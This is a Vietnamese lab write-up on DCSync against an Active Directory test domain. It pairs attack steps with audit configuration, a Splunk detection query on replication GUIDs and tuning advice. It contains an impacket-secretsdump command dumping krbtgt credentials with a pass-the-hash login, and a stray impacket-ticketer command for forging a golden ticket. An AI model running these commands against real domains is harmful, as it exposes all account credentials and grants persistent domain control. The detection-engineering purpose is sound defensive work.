# Phase 5 — DCSync (T1003.006, Event 4662)

Bối cảnh: từ LSASS dump ở Phase 4, ta đã có credential của `admin01` (Domain Admin).
Bước này dùng quyền đó để **replicate directory** — tức lấy hash của mọi account, bao gồm
`krbtgt` — mà không cần đăng nhập trực tiếp vào DC.

## 1. Cấu hình telemetry (bắt buộc trước khi chạy)

4662 chỉ sinh ra khi đối tượng có **SACL** (System Access Control List). Trên domain mới cài,
bạn cần bật audit ở đúng cấp:

```powershell
# Trên DC01
auditpol /set /subcategory:"Directory Service Access" /success:enable /failure:enable
auditpol /get /subcategory:"Directory Service Access"

# Đặt SACL lên domain object để 4662 có dữ liệu
$domainDN = "DC=lab,DC=local"
$acl = Get-Acl $domainDN
$acl.AddAccessRuleSpecific([System.Security.AccessControl.ActiveDirectoryRights]"ReadProperty",
  [System.Security.AccessControl.AccessControlType]::Allow)
Set-Acl $domainDN $acl
```

Sau khi bật, xác nhận bằng:

```powershell
Get-WinEvent -FilterHashtable @{LogName="Security"; Id=4662} -MaxEvents 100 |
  Select-Object TimeCreated,Message
```

Ba GUID replication cần theo dõi (đây là "extended right" được cấp quyền để DCSync):

| GUID | Ý nghĩa |
|---|---|
| `1131f6aa-9c07-11d1-f79f-00c04fc2dcd2` | **DS-Replication-Get-Changes** |
| `1131f6ad-9c07-11d1-f79f-00c04fc2dcd2` | **DS-Replication-Get-Changes-All** |
| `89e95b76-444d-4c62-991a-0facbeda640c` | **DS-Replication-In-Set** |

## 2. Thực thi: DCSync từ xa

Từ Kali, chạy `secretsdump` với quyền của `admin01` thực hiện DCSync req credential của krbtgt

```bash
impacket-secretsdump \
  -hashes ':<ADMIN01_NTLM_HASH>' \   → dùng NT hash của admin01, không cần plaintext
  'LAB.LOCAL/admin01@10.10.10.134' \
  -just-dc-user krbtgt  → chỉ yêu cầu credential của krbtgt
```
![alt text](../images/image-18.png)



## 3. Telemetry sinh ra

| Nguồn | Event | Nội dung |
|---|---|---|
| DC01 Security | **4662** | `admin01` request replication GUID từ `10.10.10.136` |
| DC01 Security | **4624** type 3 | logon mạng kèm theo |
| DC01 Security | **4672** | quyền đặc biệt |
| DC01 Security | **4742** | nếu sau đó có đổi mật khẩu domain |

impacket-ticketer \
  -nthash '<KRBTGT_NTLM_HASH>' \
  -domain-sid '<DOMAIN_SID>' \
  -domain 'LAB.LOCAL' \
  admin01


## 4. Detection

```spl [Potential DCSync]
index=main EventCode=4662
| search Properties_GUID="*1131f6aa-9c07-11d1-f79f-00c04fc2dcd2*"
     OR Properties_GUID="*1131f6ad-9c07-11d1-f79f-00c04fc2dcd2*"
     OR Properties_GUID="*89e95b76-444d-4c62-991a-0facbeda640c*"
| where NOT match(Account_Name,"\\$$")
| eval detection="Potential DCSync"
| table _time ComputerName Account_Domain Account_Name Access_Mask Accesses Properties_GUID Object_Name detection Logon_ID
| sort - _time
```
![alt text](../images/image-29.png)

> Dựa vào Logon_ID để xác định ai thực hiện và từ IP/máy nào, sau đó pivot sang evnet 4624 để kiểm tra authentication. Sau DCSync, kiểm tra 4768/4769, 4624 để xác định attacker có lấy Kerberos ticket và thực hiện lateral movement hay không

![alt text](../images/image-32.png)



## 5. False positive và tuning

4662 rất noisy nếu SACL rộng. Các false positive hợp lệ gồm DC-to-DC replication, backup, identity sync, migration và health-check. Tạo baseline theo:

- Subject là computer account của DC hay user account.
- Source IP thuộc danh sách DC/identity infrastructure.
- Lịch replication/backup.
- Quyền replication thực sự được cấp cho account.

Alert mạnh khi replication GUID được request từ workstation/Kali hoặc user không thuộc allowlist, đặc biệt nếu có 4624 network logon từ cùng source. **Một 4662 ngoài DC không nên bị suppress vĩnh viễn**; đây là tín hiệu có thể đồng nghĩa toàn domain bị lộ.
